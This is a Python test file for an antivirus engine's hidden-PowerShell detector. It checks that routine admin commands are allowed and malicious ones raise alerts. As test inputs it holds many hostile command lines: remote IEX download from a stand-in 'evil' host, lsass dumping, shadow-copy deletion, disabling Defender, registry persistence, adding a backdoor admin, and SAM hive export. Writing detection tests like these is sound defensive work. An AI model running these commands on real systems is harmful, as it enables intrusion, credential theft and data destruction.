"""隐藏 PowerShell 智能判断：正常运维放行、下载/编码链保留告警。"""

from __future__ import annotations

import pytest

from dreamav.guard.smart import (
    HIDDEN_POWERSHELL_PATTERN,
    is_hidden_powershell,
    judge_hidden_powershell,
)

_SYS_PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
_SYS_TRUST = {
    "level": "system", "signature": "catalog", "publisher": "",
    "reason": "系统目录 + catalog 签名",
}
_MS_TRUST = {
    "level": "publisher", "signature": "embedded", "publisher": "Microsoft Corporation",
    "reason": "有效签名",
}
_UNTRUSTED = {
    "level": "untrusted", "signature": "unsigned", "user_writable": True,
    "reason": "未签名",
}


def test_hidden_local_cmdlet_from_explorer_is_allowed() -> None:
    decision = judge_hidden_powershell(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r'powershell.exe -WindowStyle Hidden -Command "Get-ChildItem C:\Logs"',
        parent_name="explorer.exe",
    )
    assert decision.allow is True
    assert decision.verdict == "allow"
    assert decision.score < 4


def test_hidden_download_is_alerted() -> None:
    decision = judge_hidden_powershell(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell -w hidden -nop -c IEX (New-Object Net.WebClient)."
        "DownloadString('http://evil/a.ps1')",
        parent_name="explorer.exe",
    )
    assert decision.allow is False
    assert decision.score >= 4


def test_hidden_encoded_from_user_path_is_alerted() -> None:
    decision = judge_hidden_powershell(
        r"C:\Users\Public\powershell.exe",
        "powershell -w hidden -enc SQBFAFgA",
        parent_name="explorer.exe",
    )
    assert decision.allow is False
    assert decision.score >= 4


def test_hidden_from_office_parent_is_alerted() -> None:
    decision = judge_hidden_powershell(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        'powershell -w hidden -Command "Get-ChildItem C:\\Logs"',
        parent_name="winword.exe",
    )
    assert decision.allow is False


def test_judge_returns_serializable_factors() -> None:
    decision = judge_hidden_powershell(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell -w hidden -c Get-Process",
        parent_name="explorer.exe",
    )
    payload = decision.to_dict()
    assert payload["score"] == decision.score
    assert "base" in payload["factors"]


def test_guard_uses_smart_allow_for_local_cmdlet() -> None:
    from dreamav.guard import Guard

    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        exe = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        cmd = r'powershell.exe -WindowStyle Hidden -Command "Get-ChildItem C:\Logs"'
        guard._on_process_behavior(exe, 515151, "powershell.exe", cmd,
                                   parent_pid=1000, parent_name="explorer.exe")
        guard._on_process(exe, 515151, "powershell.exe", cmd)
        events = guard.events()
        assert any(e.get("rule") == "cmd.ps_hidden" and e.get("action") == "allowed"
                   for e in events)
        assert not any(e.get("rule") == "cmd.ps_hidden" and e.get("action") == "observed"
                       for e in events)
    finally:
        guard.stop()


def test_guard_keeps_alert_for_encoded_hidden_powershell() -> None:
    from dreamav.guard import Guard

    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        exe = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        cmd = "powershell.exe -w hidden -NoP -enc SQBFAFgA"
        guard._on_process_behavior(exe, 525252, "powershell.exe", cmd,
                                   parent_pid=1000, parent_name="explorer.exe")
        guard._on_process(exe, 525252, "powershell.exe", cmd)
        events = guard.events()
        hit = [e for e in events if e.get("smart")]
        assert hit and all(e.get("action") == "observed" for e in hit)
    finally:
        guard.stop()


@pytest.mark.parametrize("command", [
    "powershell -w hidden -c Get-Process",
    "powershell.exe -w h -NoProfile -Command Get-Process",
    "powershell -win Hidden -c Get-Process",
    "powershell -wind hidden -c Get-Process",
    "powershell -windowsty Hidden -c Get-Process",
    "powershell -windowstyl Hidden -c Get-Process",
    "powershell -w hi -c Get-Process",
    "powershell -w hid -c Get-Process",
    "powershell -w hidd -c Get-Process",
    "powershell -w hidde -c Get-Process",
    "ps.exe -w hidden -e SQBFAFgA",
    "powershell -WindowStyle h -c Get-Process",
    "pwsh -WindowStyle Hidden -Command Get-Process",
])
def test_hidden_powershell_pattern_recognizes_common_abbreviations(command: str) -> None:
    assert is_hidden_powershell(command) is True
    import re

    assert re.search(HIDDEN_POWERSHELL_PATTERN, command, re.I) is not None


@pytest.mark.parametrize("command", [
    "powershell -WindowStyle Normal -c Get-Process",
    "powershell -w Normal -c Get-Process",
    "powershell -NoProfile -c Get-Process",
    "pwsh -NoLogo -c Get-Process",
])
def test_hidden_powershell_pattern_ignores_visible_or_unrelated_switches(command: str) -> None:
    assert is_hidden_powershell(command) is False


def test_readonly_pipeline_is_allowed_but_safe_prefix_followed_by_mutation_is_not() -> None:
    safe = judge_hidden_powershell(
        _SYS_PS,
        'powershell -w hidden -Command "Get-Process | Select-Object Name,Id"',
        parent_name="explorer.exe", process_trust=_SYS_TRUST,
    )
    assert safe.allow is True
    assert safe.factors["command_body_kind"] == "safe"

    chained = judge_hidden_powershell(
        _SYS_PS,
        r'powershell -w hidden -Command "Get-ChildItem C:\Logs; Remove-Item C:\Windows -Recurse -Force"',
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert chained.allow is False
    assert chained.factors["command_body_kind"] == "mixed"
    assert "mixed_readonly_prefix" in chained.factors["matched_factors"]
    assert "destructive_recursive" in chained.factors["hard_factors"]

    pipe_to_write = judge_hidden_powershell(
        _SYS_PS,
        r'powershell -w hidden -c "Get-Process | Stop-Process -Name lsass"',
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert pipe_to_write.allow is False
    assert pipe_to_write.factors["command_body_kind"] == "unknown"
    assert "critical_process_termination" in pipe_to_write.factors["hard_factors"]


@pytest.mark.parametrize("bad", [
    r"C:\Users\Public\powershell.exe",
    r"C:\Users\me\AppData\Local\Temp\powershell.exe",
    r"D:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe.bak",
])
def test_path_substring_cannot_buy_trust_for_readonly_command(bad: str) -> None:
    decision = judge_hidden_powershell(
        bad, "powershell -w hidden -Command Get-ChildItem C:\\Logs",
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust={"level": "unknown"}, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert decision.factors["canonical_powershell_path"] is False


def test_untrusted_or_impostor_powershell_cannot_use_canonical_path() -> None:
    for trust in (
        {"level": "untrusted", "impostor": True, "signature": "invalid",
         "reason": "系统目录文件签名损坏"},
        {"level": "untrusted", "user_writable": True, "reason": "用户可写目录"},
    ):
        decision = judge_hidden_powershell(
            _SYS_PS, "powershell -w hidden -Command Get-Process",
            parent_name="explorer.exe", process_trust=trust,
        )
        assert decision.allow is False
        assert any(c["id"] == "untrusted_process" for c in decision.factors["contributors"])


def test_spoofed_parent_name_and_user_writable_parent_are_not_trusted() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, "powershell -w hidden -Command Get-ChildItem C:\\Logs",
        parent_name="explorer.exe",
        parent_exe=r"C:\Users\me\AppData\Local\Temp\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_UNTRUSTED,
    )
    assert decision.allow is False
    assert any(c["id"] == "untrusted_parent" for c in decision.factors["contributors"])


def test_parent_name_path_mismatch_is_recorded_and_does_not_get_signature_discount() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, "powershell -w hidden -Command Get-ChildItem C:\\Logs",
        parent_name="explorer.exe", parent_exe=r"C:\Windows\System32\cmd.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.factors["parent_name_path_mismatch"] is True
    assert not any(c["id"] == "trusted_parent_signature" for c in decision.factors["contributors"])


def test_office_parent_stays_alert_even_with_signed_parent_and_readonly_command() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, 'powershell -w hidden -Command "Get-ChildItem C:\\Logs"',
        parent_name="winword.exe", parent_exe=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        process_trust=_SYS_TRUST, parent_trust=_MS_TRUST,
    )
    assert decision.allow is False
    assert "high_risk_parent" in decision.factors["matched_factors"]


@pytest.mark.parametrize("command", [
    "powershell.exe -w hidden -NoP -e SQBFAFgA",
    "powershell.exe -w hidden -ec SQBFAFgA",
    "powershell.exe -w hidden -en SQBFAFgA",
    "powershell.exe -w hidden -encod SQBFAFgA",
    "powershell.exe -w hidden -encoded SQBFAFgA",
    "powershell.exe -w hidden -encodedc SQBFAFgA",
    "powershell.exe -w hidden -encodedco SQBFAFgA",
    "pwsh.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA",
    "powershell.exe -w hidden -EncodedArguments SQBFAFgA",
])
def test_encoded_parameter_abbreviations_are_hard_alert(command: str) -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe",
        parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert "encoded" in decision.factors["hard_factors"]


def test_bypass_only_is_not_enough_to_alert_verified_hidden_admin_command() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS,
        "powershell -w hidden -NoProfile -ExecutionPolicy Bypass -Command Get-Process",
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is True
    assert decision.factors.get("bypass") is True


@pytest.mark.parametrize("command, factor", [
    (
        r"powershell -w hidden -c Set-ItemProperty -Path HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name X -Value calc.exe",
        "sensitive_registry_write",
    ),
    (
        r"powershell -w hidden -c New-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name Shell -Value evil.exe",
        "sensitive_registry_write",
    ),
    (
        r"powershell -w hidden -c reg.exe add 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender' /v DisableAntiSpyware /t REG_DWORD /d 1 /f",
        "sensitive_registry_write",
    ),
    (
        r"powershell -w hidden -c New-Item -Path 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe' -Force",
        "sensitive_registry_write",
    ),
])
def test_sensitive_registry_write_is_detected(command: str, factor: str) -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert factor in decision.factors["hard_factors"]
    assert any(item["sensitivity"] == "sensitive" for item in decision.factors["registry_targets"])


def test_readonly_registry_query_is_not_treated_as_persistence() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS,
        r"powershell -w hidden -c Get-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'",
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is True
    assert "sensitive_registry_write" not in decision.factors


def test_registry_path_read_in_another_statement_does_not_make_normal_write_sensitive() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS,
        r"powershell -w hidden -c Get-ItemProperty -Path HKCU:\Software\Microsoft\Windows\CurrentVersion\Run; "
        r"Set-ItemProperty -Path HKCU:\Software\Vendor\App -Name Theme -Value Dark",
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert "sensitive_registry_write" not in decision.factors
    assert any(item["sensitivity"] == "normal" for item in decision.factors["registry_targets"])


def test_registry_object_delete_after_read_and_backtick_obfuscation_is_sensitive() -> None:
    command = (
        "powershell -w hidden -Command \"$k = Get-Item 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'; "
        "$k.Del`ete()\""
    )
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert "sensitive_registry_write" in decision.factors["hard_factors"]


def test_registry_path_string_concatenation_is_normalized_and_sensitive() -> None:
    command = (
        "powershell -w hidden -Command \"Set-ItemProperty -Path "
        "('HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\' + 'Run') "
        "-Name X -Value calc.exe\""
    )
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe",
        parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert "sensitive_registry_write" in decision.factors["hard_factors"]


def test_registry_variable_path_set_itemproperty_is_sensitive() -> None:
    command = (
        "powershell -w hidden -Command \"$k = 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'; "
        "Set-ItemProperty -Path $k -Name X -Value evil.exe\""
    )
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert "sensitive_registry_write" in decision.factors["hard_factors"]


@pytest.mark.parametrize("command, factor", [
    (
        r"powershell -w hidden -c Add-MpPreference -ExclusionPath 'C:\Users\Public'",
        "tamper_protection",
    ),
    (
        r"powershell -w hidden -c Set-MpPreference -DisableRealtimeMonitoring $true",
        "tamper_protection",
    ),
    (
        r"powershell -w hidden -c vssadmin delete shadows /all /quiet",
        "destructive_system",
    ),
    (
        r"powershell -w hidden -c 'procdump.exe -ma lsass.exe C:\temp\lsass.dmp'",
        "credential_access",
    ),
    (
        r"powershell -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://evil/a.ps1')",
        "download",
    ),
])
def test_high_confidence_harmful_actions_stay_alert(command: str, factor: str) -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert factor in decision.factors["hard_factors"]


def test_backtick_obfuscated_iex_is_normalized_and_detected() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, "powershell -w hidden -c I`E`X (New-Object Net.WebClient).DownloadString('http://evil')",
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert "obfuscated_escapes" in decision.factors["hard_factors"]
    assert "download" in decision.factors["hard_factors"]


def test_signed_installer_temp_script_is_allowed_but_explorer_temp_script_is_not() -> None:
    command = (r"powershell -w hidden -NoProfile -ExecutionPolicy Bypass "
               r"-File C:\Users\me\AppData\Local\Temp\setup.ps1")
    installer = judge_hidden_powershell(
        _SYS_PS, command, parent_name="msiexec.exe", parent_exe=r"C:\Windows\System32\msiexec.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert installer.allow is True
    assert installer.factors.get("installer_script_exception") is True

    explorer = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert explorer.allow is False
    assert "user_script" in explorer.factors["hard_factors"]

    with_encoded = judge_hidden_powershell(
        _SYS_PS, command + " -EncodedCommand SQBFAFgA",
        parent_name="msiexec.exe", parent_exe=r"C:\Windows\System32\msiexec.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert with_encoded.allow is False
    assert "encoded" in with_encoded.factors["hard_factors"]


def test_stale_smart_cache_is_not_reused_for_different_command_same_pid() -> None:
    from dreamav.guard import Guard

    # 开启系统进程回调，模拟行为回调先到、_on_process 后到的正常顺序。
    guard = Guard({"mode": "monitor", "include_system_processes": True},
                  engine_factory=lambda: None)
    try:
        pid = 535353
        benign = "powershell.exe -w hidden -Command Get-Process"
        stale_benign = "powershell.exe -w hidden -Command Get-ChildItem C:\\Logs"
        malicious = "powershell.exe -w hidden -EncodedCommand SQBFAFgA"
        guard._on_process_behavior(_SYS_PS, pid, "powershell.exe", stale_benign,
                                   parent_pid=0, parent_name="explorer.exe")
        guard._on_process_behavior(_SYS_PS, pid, "powershell.exe", benign,
                                   parent_pid=0, parent_name="explorer.exe")
        guard._on_process(_SYS_PS, pid, "powershell.exe", malicious)
        events = guard.events()
        hits = [e for e in events if e.get("rule") == "cmd.powershell_encoded"]
        assert hits and all(e.get("action") == "observed" for e in hits)
        assert not any(e.get("action") == "allowed" and e.get("rule") == "cmd.ps_hidden"
                       for e in events)
    finally:
        guard.stop()


def test_default_guard_delivers_smart_event_for_system32_from_behavior_callback() -> None:
    """默认不扫描 System32，但隐藏 powershell.exe 必须在行为回调里得到结论。"""
    from dreamav.guard import Guard

    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        exe = _SYS_PS
        cmd = 'powershell.exe -WindowStyle Hidden -Command "Get-Process"'
        guard._on_process_behavior(exe, 545454, "powershell.exe", cmd,
                                   parent_pid=0, parent_name="explorer.exe")
        events = guard.events()
        hits = [e for e in events if e.get("rule") == "cmd.ps_hidden"]
        assert len(hits) == 1
        assert hits[0]["action"] == "allowed"
        assert hits[0]["smart"]["verdict"] == "allow"
        assert hits[0]["smart"]["factors"]["threshold"] == 4
    finally:
        guard.stop()


def test_default_guard_alerts_encoded_hidden_system32_without_on_process() -> None:
    from dreamav.guard import Guard

    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        cmd = "powershell.exe -w hidden -NoP -enc SQBFAFgA"
        guard._on_process_behavior(_SYS_PS, 555555, "powershell.exe", cmd,
                                   parent_pid=0, parent_name="explorer.exe")
        events = guard.events()
        hits = [e for e in events if e.get("smart") and e.get("rule") == "cmd.powershell_encoded"]
        assert len(hits) == 1
        assert hits[0]["action"] == "observed"
        assert hits[0]["smart"]["verdict"] == "alert"
        assert "encoded" in hits[0]["smart"]["factors"]["hard_factors"]
    finally:
        guard.stop()


def test_decision_payload_contains_trust_and_hard_evidence_fields() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS,
        r"powershell -w hidden -Command Set-ItemProperty -Path HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name X -Value evil.exe",
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    payload = decision.to_dict()
    assert payload["factors"]["process_trust"]["level"] == "system"
    assert payload["factors"]["parent_trust"]["level"] == "system"
    assert payload["factors"]["registry_targets"]
    assert payload["factors"]["hard_factors"]
    import json

    json.dumps(payload, ensure_ascii=False)


@pytest.mark.parametrize("command, expected_rule", [
    (
        r'powershell.exe -w hidden -Command "net localgroup administrators backdoor /add"',
        "cmd.localgroup_admin",
    ),
    (
        r'powershell.exe -w hidden -c "sc.exe config mpssvc start= disabled"',
        "cmd.security_service_disable",
    ),
    (
        r'powershell.exe -w hidden -c "certutil -decode C:\temp\a.b64 C:\temp\a.exe"',
        "cmd.certutil_decode",
    ),
    (
        r'powershell.exe -w hidden -Command "reg save HKEY_LOCAL_MACHINE\SAM C:\temp\sam.hiv"',
        "cmd.credential_hive_dump",
    ),
    (
        'powershell.exe -w hidden -c "Set-MpPreference `\n-DisableIOAVProtection $true"',
        "cmd.defender_disable",
    ),
])
def test_smart_never_swallows_another_command_rule(command: str, expected_rule: str | None) -> None:
    from dreamav.guard import Guard

    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        guard._on_process_behavior(_SYS_PS, 565656, "powershell.exe", command,
                                   parent_pid=0, parent_name="explorer.exe")
        events = [e for e in guard.events() if e.get("kind") == "process"]
        assert events
        assert all(e.get("action") != "allowed" for e in events)
        if expected_rule is not None:
            assert any(e.get("rule") == expected_rule and e.get("action") == "observed"
                       for e in events)
    finally:
        guard.stop()


@pytest.mark.parametrize("command", [
    r"powershell -w hidden -Command '& $env:PAYLOAD'",
    r'''powershell -w hidden -Command "& ('I'+'nvoke-Expression') 'whoami'"''',
    r"powershell -w hidden -Command Start-Process $env:TEMP\a.exe",
    r"powershell -w hidden -Command -",
    r"powershell -w hidden -fi C:\Users\Public\run.ps1",
    r"powershell -w hidden -File $env:TEMP\run.ps1",
    r"powershell -w hidden -File \\server\share\run.ps1",
    r'powershell -w hidden -Command Set-Content -Path "C:\Users\me\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.ps1" -Value x',
    r"powershell -w hidden -Command New-Service -Name Foo -BinaryPathName C:\Users\Public\a.exe",
    "powershell -w hidden -c \"Start-Process powershell -WindowStyle Hidden -ArgumentList '-EncodedCommand',SQBFAFgA\"",
])
def test_additional_dynamic_invocation_and_persistence_bypasses_are_alerted(command: str) -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False, (command, decision.factors)
    assert decision.factors["hard_factors"], (command, decision.factors)


@pytest.mark.parametrize("command", [
    r"powershell -w hidden -Command Get-Content C:\Logs\iex.log",
    r"powershell -w hidden -Command Select-String -Path C:\Logs\a.log -Pattern 'mimikatz'",
    r"powershell -w hidden -Command Write-Output 'Invoke-Expression'",
    r"powershell -w hidden -Command Get-Content C:\Logs\downloadstring.txt",
    r"powershell -w hidden -Command Get-Content C:\Logs\Set-MpPreference.log",
    r"powershell -w hidden -Command Get-ChildItem 'C:\Logs\Remove-Item'",
])
def test_readonly_command_literals_do_not_trigger_keyword_false_positives(command: str) -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is True, (command, decision.factors)
    assert decision.factors["command_body_kind"] == "safe"


def test_service_restart_pipeline_from_signed_taskhost_is_not_flagged_as_masquerade() -> None:
    decision = judge_hidden_powershell(
        _SYS_PS,
        'powershell -w hidden -Command "Get-Service -Name ContosoAgent | Restart-Service"',
        parent_name="taskhostw.exe", parent_exe=r"C:\Windows\System32\taskhostw.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is True
    assert decision.factors["command_body_kind"] == "unknown"
    assert "mixed_readonly_prefix" not in decision.factors.get("matched_factors", [])


def test_process_callback_does_not_synchronously_call_trust_evaluate(monkeypatch) -> None:
    """冷路径 WinVerifyTrust/整文件哈希不得在进程事件回调线程执行。"""
    from dreamav.guard import Guard
    from dreamav.guard import core as core_mod

    def forbid(_path):  # noqa: ANN001
        raise AssertionError("evaluate_caller must not run in process callback")

    monkeypatch.setattr(core_mod, "evaluate_caller", forbid)
    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        cmd = 'powershell.exe -WindowStyle Hidden -Command "Get-Process"'
        guard._on_process_behavior(_SYS_PS, 575757, "powershell.exe", cmd,
                                   parent_pid=0, parent_name="explorer.exe")
        events = [e for e in guard.events() if e.get("rule") == "cmd.ps_hidden"]
        assert events and events[0]["action"] == "allowed"
    finally:
        guard.stop()


def test_workbuddy_style_signed_app_relative_build_script_is_allowed() -> None:
    """火绒误报样例：已签名 WorkBuddy 隐藏 PowerShell 执行相对构建脚本应放行。"""
    cmd = (
        r'C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.EXE -NoProfile '
        r'-NonInteractive -WindowStyle Hidden -Command "Set-ExecutionPolicy -Scope Process '
        r'-ExecutionPolicy Bypass -Force'
        "\n"
        r"Set-Location 'C:\Users\AORUSXTREME\WorkBuddy\2026-11-09-15-43-33\PersonalToolkit'"
        "\n"
        r"& .\build-installer.ps1 *> build-1.3.5.log"
        "\n"
        r'"EXIT=$LASTEXITCODE"'
        "\n"
        r'Get-Content build-1.3.5.log -Tail 50"'
    )
    parent = r"C:\Program Files\WorkBuddy\versions\5.13.2\WorkBuddy-app.exe"
    publisher = {
        "level": "publisher", "signature": "embedded", "publisher": "WorkBuddy",
        "reason": "有效签名",
    }
    warm = judge_hidden_powershell(
        _SYS_PS, cmd, parent_name="WorkBuddy-app.exe", parent_exe=parent,
        process_trust=_SYS_TRUST, parent_trust=publisher,
    )
    assert warm.allow is True
    assert warm.score < 4
    assert warm.factors.get("hard_factors") == []
    assert "relative_local_execution" in warm.factors.get("matched_factors", [])

    # 首次事件尚未预热到父进程签名缓存时也不能因相对路径误报。
    cold = judge_hidden_powershell(
        _SYS_PS, cmd, parent_name="WorkBuddy-app.exe", parent_exe=parent,
        process_trust=_SYS_TRUST, parent_trust=None,
    )
    assert cold.allow is True
    assert cold.factors.get("hard_factors") == []


@pytest.mark.parametrize("command", [
    r'''powershell -w hidden -c "& 'C:\Users\Public\payload.ps1'"''',
    r'''powershell -w hidden -c "& C:\Users\Public\payload.ps1"''',
    r'''powershell -w hidden -c "& 'C:\Users\Public\evil.exe'"''',
    r'''powershell -w hidden -c ". 'C:\Users\me\AppData\Local\Temp\payload.ps1'"''',
    r'''powershell -w hidden -c "& $env:TEMP\payload.ps1"''',
    r'''powershell -w hidden -c "& 'C:\ProgramData\payload.exe'"''',
    r'''powershell -w hidden -c "Start-Process C:\ProgramData\evil.exe"''',
    r'''powershell -w hidden -c "& '\\server\share\payload.ps1'"''',
])
def test_quoted_or_direct_user_path_invocation_is_hard_evidence(command: str) -> None:
    decision = judge_hidden_powershell(
        _SYS_PS, command, parent_name="explorer.exe",
        parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is False
    assert "user_path_invocation" in decision.factors["hard_factors"]


@pytest.mark.parametrize("parent_name, parent_exe, should_allow", [
    ("explorer.exe", r"C:\Windows\explorer.exe", False),
    ("cmd.exe", r"C:\Windows\System32\cmd.exe", False),
    ("WorkBuddy-app.exe", r"C:\Program Files\WorkBuddy\versions\5.13.2\WorkBuddy-app.exe", True),
    ("Code.exe", r"C:\Users\me\AppData\Local\Programs\Microsoft VS Code\Code.exe", True),
])
def test_relative_script_invocation_requires_signed_publisher_parent(
    parent_name: str, parent_exe: str, should_allow: bool,
) -> None:
    if parent_name == "WorkBuddy-app.exe":
        parent_trust = {"level": "publisher", "signature": "embedded",
                        "publisher": "WorkBuddy", "reason": "有效签名"}
    elif parent_name == "Code.exe":
        parent_trust = {"level": "publisher", "signature": "embedded",
                        "publisher": "Microsoft Corporation", "reason": "有效签名",
                        "user_writable": True}
    else:
        parent_trust = _SYS_TRUST
    decision = judge_hidden_powershell(
        _SYS_PS, r'powershell -w hidden -c "Set-Location C:\Users\me\proj; & .\build.ps1"',
        parent_name=parent_name, parent_exe=parent_exe,
        process_trust=_SYS_TRUST, parent_trust=parent_trust,
    )
    assert decision.allow is should_allow, (parent_name, decision.factors)


def test_signed_microsoft_pwsh_in_user_appdata_is_not_treated_as_impostor() -> None:
    exe = r"C:\Users\me\AppData\Local\Programs\PowerShell\7\pwsh.exe"
    trust = {"level": "publisher", "signature": "embedded",
             "publisher": "Microsoft Corporation", "reason": "有效签名",
             "user_writable": True}
    decision = judge_hidden_powershell(
        exe, r'pwsh -w hidden -c "Get-Process"',
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=trust, parent_trust=_SYS_TRUST,
    )
    assert decision.allow is True
    assert "untrusted_process" not in decision.factors.get("matched_factors", [])
